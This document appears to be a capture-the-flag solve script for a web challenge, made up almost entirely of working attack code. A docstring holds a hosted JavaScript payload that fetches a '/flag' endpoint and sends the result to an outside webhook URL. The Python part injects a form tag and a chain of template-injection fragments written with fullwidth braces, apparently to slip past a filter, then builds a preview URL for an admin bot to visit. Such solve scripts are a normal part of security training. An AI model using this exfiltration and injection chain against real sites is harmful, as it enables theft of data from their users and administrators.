"""
First host payload.js somewhere
```
export default {
  async fetch(request) {
    const payload = `
const EXFIL_URL = "YOUR_WEBHOOK_URL";

(async function () {
    try {
        const res = await fetch('/flag');
        const data = await res.json();
        const url = EXFIL_URL + "?flag=" + encodeURIComponent(data.flag);
        fetch(url, { mode: 'no-cors' });
    } catch (e) {}
})();
`;

    return new Response(payload, {
      headers: {
        'Content-Type': 'application/javascript',
        'Access-Control-Allow-Origin': '*'
      }
    });
  }
};
```
"""


import requests
import re
from urllib.parse import urljoin, urlencode

BASE_URL = "https://vuelentine.challs.etin4040tpyrc.win"

session = requests.Session()
session.timeout = 10
def extract_uuid(response):
    response.raise_for_status()

    match = re.search(
        r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-"
        r"[0-9a-f]{4}-[0-9a-f]{12}",
        response.url,
        re.I
    )

    if not match:
        raise ValueError(
            f"No UUID found in final URL: {response.url}"
        )

    return match.group(0)

def send_test(endpoint, message):
    response = session.get(
        urljoin(BASE_URL, endpoint),
        params={"msg": message},
        timeout=10
    )

    return extract_uuid(response)
letter = send_test(
    "/setTestLetter",
    '¼form name="cardConfig" data-src="YOUR_HOSTED_PAYLOAD>.JS/"¾'
)

tags = []
payloads = [
    '｛｛z=0｝｝',
    '｛｛a=`｝｝',
    '｛｛iiii｝｝',
    '｛｛`[z]｝｝',
    '｛｛a+=`｝｝',
    '｛｛nnnn｝｝',
    '｛｛`[z]｝｝',
    '｛｛a+=`｝｝',
    '｛｛iiii｝｝',
    '｛｛`[z]｝｝',
    '｛｛a+=`｝｝',
    '｛｛tttt｝｝',
    '｛｛`[z]｝｝',
    '｛｛T[a]｝｝',
]
for p in payloads:
    tags.append(send_test("/setTestTag", p))

print(f"letter: {letter}")

for i, tag in enumerate(tags, 1):
    print(f"tag{i}: {tag}")

preview_url = (
    f"{BASE_URL}/preview.html?"
    + urlencode({
        "card": letter,
        "tags": ",".join(tags)
    })
)


# submit this url to the /sendAdminURL endpoint 

print("\nPreview URL:")
print(preview_url)
